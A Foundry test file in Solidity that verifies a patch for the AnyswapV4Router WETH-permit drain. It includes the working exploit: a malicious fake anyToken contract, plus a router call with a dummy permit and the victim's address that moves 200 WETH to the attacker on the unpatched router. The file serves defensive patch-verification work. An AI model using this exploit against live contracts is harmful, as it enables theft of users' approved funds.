// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the AnyswapV4Router WETH-permit drain (Jul 2025).
//
// The fix (patch/fix.diff): the three `*WithPermit` swap-out functions of
// AnyswapV4Router require `from == msg.sender`, so the router only ever pulls the
// caller's own underlying (the invariant of Multichain's later AnyswapV6Router,
// which removed these entry points). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/AnyswapV4Router.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-07-AnyswapWETHPermit_exp -vv

interface IWETHLike {
    function deposit() external payable;
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IRouter {
    function anySwapOutUnderlyingWithPermit(
        address from,
        address token,
        address to,
        uint256 amount,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForTokensUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForNativeUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;
}

address constant ATTACKER = 0xC0ffeEBABE5D496B2DDE509f9fa189C25cF29671;
address constant ROUTER_ADDR = 0x6b7a87899490EcE95443e979cA9485CBE7E71522;
address constant VICTIM = 0x4527106ae1A661A9D2Ffc22575baCdaaCb5e51e0;
address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
uint256 constant STOLEN = 200 ether;

/// The attacker's stand-in AnySwap token from test/AnyswapWETHPermit_exp.sol (unchanged).
contract MaliciousAnyswapToken {
    IWETHLike private immutable weth;
    address private immutable owner;

    constructor(address underlyingToken, address tokenOwner) {
        weth = IWETHLike(underlyingToken);
        owner = tokenOwner;
    }

    function underlying() external view returns (address) {
        return address(weth);
    }

    function depositVault(uint256 amount, address) external pure returns (uint256) {
        return amount;
    }

    function burn(address, uint256) external pure returns (bool) {
        return true;
    }

    function sweep(address to) external {
        require(msg.sender == owner, "only owner");
        weth.transfer(to, weth.balanceOf(address(this)));
    }
}

/// Minimal honest anyToken (AnyswapV1ERC20 shape) for the functionality tests:
/// depositVault mints against underlying already received, burn is router-only.
contract HonestAnyToken {
    address public immutable underlying;
    address public immutable router;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    constructor(address _underlying, address _router) {
        underlying = _underlying;
        router = _router;
    }

    function depositVault(uint256 amount, address to) external returns (uint256) {
        require(msg.sender == router, "only router");
        require(IWETHLike(underlying).balanceOf(address(this)) >= totalSupply + amount, "not backed");
        balanceOf[to] += amount;
        totalSupply += amount;
        return amount;
    }

    function burn(address from, uint256 amount) external returns (bool) {
        require(msg.sender == router, "only router");
        balanceOf[from] -= amount;
        totalSupply -= amount;
        return true;
    }
}

contract AnyswapWETHPermitPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6b7a87899490ece95443e979ca9485cbe7e71522.hex";
    IRouter constant ROUTER = IRouter(ROUTER_ADDR);
    IWETHLike constant WETH = IWETHLike(WETH_ADDR);

    MaliciousAnyswapToken private maliciousToken;

    event LogAnySwapOut(
        address indexed token, address indexed from, address indexed to, uint256 amount, uint256 fromChainID, uint256 toChainID
    );

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 23_026_899);
        vm.label(ROUTER_ADDR, "AnyswapV4Router");
        vm.label(WETH_ADDR, "WETH");
        vm.label(VICTIM, "Victim");
        vm.label(ATTACKER, "Attacker");
        // CREATE2 with a fixed salt: the dumped state already has code at this test's first CREATE address.
        maliciousToken = new MaliciousAnyswapToken{salt: keccak256("malicious")}(WETH_ADDR, ATTACKER);

        // Same-block victim funding, as in the PoC; the MAX router allowance is on-chain state.
        vm.deal(VICTIM, STOLEN);
        vm.prank(VICTIM);
        WETH.deposit{value: STOLEN}();
        assertEq(WETH.allowance(VICTIM, ROUTER_ADDR), type(uint256).max, "standing MAX approval to the router");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC's attack: the router call with a dummy permit, then the sweep.
    function _attack() internal {
        vm.startPrank(ATTACKER);
        ROUTER.anySwapOutUnderlyingWithPermit(
            VICTIM, address(maliciousToken), ATTACKER, STOLEN, block.timestamp + 1, 0, bytes32(0), bytes32(0), block.chainid
        );
        maliciousToken.sweep(ATTACKER);
        vm.stopPrank();
    }

    /// Control: on the original router the attack moves the victim's 200 WETH to the attacker.
    function test_vulnerable_drainsVictimWeth() public {
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        uint256 attackerBefore = WETH.balanceOf(ATTACKER);

        _attack();

        emit log_named_decimal_uint("vulnerable: victim WETH before", victimBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim WETH after", WETH.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH gained", WETH.balanceOf(ATTACKER) - attackerBefore, 18);
        assertEq(WETH.balanceOf(VICTIM), victimBefore - STOLEN, "victim drained");
        assertEq(WETH.balanceOf(ATTACKER), attackerBefore + STOLEN, "attacker got the WETH");
    }

    /// The patched router: the same router call reverts and the victim keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        uint256 attackerBefore = WETH.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutUnderlyingWithPermit(
            VICTIM, address(maliciousToken), ATTACKER, STOLEN, block.timestamp + 1, 0, bytes32(0), bytes32(0), block.chainid
        );
        // The sweep has nothing to forward.
        vm.prank(ATTACKER);
        maliciousToken.sweep(ATTACKER);

        emit log_named_decimal_uint("patched: victim WETH after", WETH.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker WETH after", WETH.balanceOf(ATTACKER), 18);
        assertEq(WETH.balanceOf(VICTIM), victimBefore, "victim keeps its WETH");
        assertEq(WETH.balanceOf(ATTACKER), attackerBefore, "attacker gets nothing");
        assertEq(WETH.balanceOf(address(maliciousToken)), 0, "nothing reached the fake token");
    }

    /// The two path-based permit variants share the bug and are guarded the same way,
    /// even with an honest anyToken as path[0].
    function test_patched_pathPermitVariantsRejectThirdParty() public {
        _applyPatch();
        HonestAnyToken anyWeth = new HonestAnyToken{salt: keccak256("honest")}(WETH_ADDR, ROUTER_ADDR);
        address[] memory path = new address[](2);
        path[0] = address(anyWeth);
        path[1] = WETH_ADDR;
        uint256 victimBefore = WETH.balanceOf(VICTIM);

        vm.startPrank(ATTACKER);
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForTokensUnderlyingWithPermit(
            VICTIM, STOLEN, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForNativeUnderlyingWithPermit(
            VICTIM, STOLEN, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );
        vm.stopPrank();
        assertEq(WETH.balanceOf(VICTIM), victimBefore, "victim keeps its WETH");
    }

    /// Honest use still works: the owner swaps out its own WETH through the permit
    /// entry point (from == msg.sender). The WETH moves into the anyToken, anyTokens are
    /// minted to and burned from the owner, and LogAnySwapOut is emitted for the bridge.
    function test_patched_ownerSwapOutWithPermitStillWorks() public {
        _applyPatch();
        HonestAnyToken anyWeth = new HonestAnyToken{salt: keccak256("honest")}(WETH_ADDR, ROUTER_ADDR);
        uint256 amount = 10 ether;
        address recipient = makeAddr("recipient");
        uint256 victimBefore = WETH.balanceOf(VICTIM);

        vm.expectEmit(true, true, true, true, ROUTER_ADDR);
        emit LogAnySwapOut(address(anyWeth), VICTIM, recipient, amount, block.chainid, 56);
        vm.prank(VICTIM);
        ROUTER.anySwapOutUnderlyingWithPermit(
            VICTIM, address(anyWeth), recipient, amount, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );

        assertEq(WETH.balanceOf(VICTIM), victimBefore - amount, "owner paid its own WETH");
        assertEq(WETH.balanceOf(address(anyWeth)), amount, "anyToken holds the underlying");
        assertEq(anyWeth.balanceOf(VICTIM), 0, "minted anyTokens were burned");
        assertEq(anyWeth.totalSupply(), 0, "burned for the cross-chain mint");
    }
}
